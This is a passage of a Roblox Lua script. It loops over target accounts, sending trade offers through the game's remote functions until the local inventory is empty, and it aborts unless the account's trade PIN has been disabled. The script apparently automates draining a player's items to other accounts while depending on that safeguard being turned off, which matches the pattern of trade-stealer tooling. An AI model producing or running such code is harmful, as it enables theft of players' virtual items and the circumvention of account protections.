			continue
		end

		if trading then
			continue
		end

		-- nothing left to give: idle instead of spamming empty offers
		local remaining = snapshot()
		if #remaining == 0 and tradesDone > 0 then
			task.wait(15)
			continue
		end

		trading = true
		local sent = false
		pcall(function()
			sent = SendTradeOffer:InvokeServer(target) == true
		end)
		if sent then
			log("offer sent to", target.Name)
		else
			trading = false
		end

		-- give them a moment to accept before the rotation moves on. `trading` is
		-- already true from the send, so watch the game's own trade state instead.
		local waitUntil = time() + 2.5
		local accepted = false
		while time() < waitUntil do
			if LocalPlayer:GetAttribute("IsTrading") or not trading then
				accepted = trading
				break
			end
			task.wait(0.1)
		end

		if not accepted and trading then
			-- nobody accepted: withdraw so the next account can be asked
			pcall(function()
				CancelTrade:InvokeServer()
			end)
			trading = false
			task.wait(0.4)
		end
		task.wait(CONFIG.OFFER_RETRY)
	end
end)

-- PIN: blocks the offer loop until it resolves
if CONFIG.DISABLE_PIN then
	task.spawn(function()
		local data = Replion.Client:WaitReplion("Data")
		local ok, gc = pcall(require, LocalPlayer.PlayerScripts.Controllers.GuiController)
		local pinOk = askPin(ok and gc or { Open = function() end }, data)
		if not pinOk and CONFIG.PIN_REQUIRED then
			pinAborted = true
			log("PIN not disabled — aborting before any offer")
		end
		pinDone = true
	end)
else
	pinDone = true
end
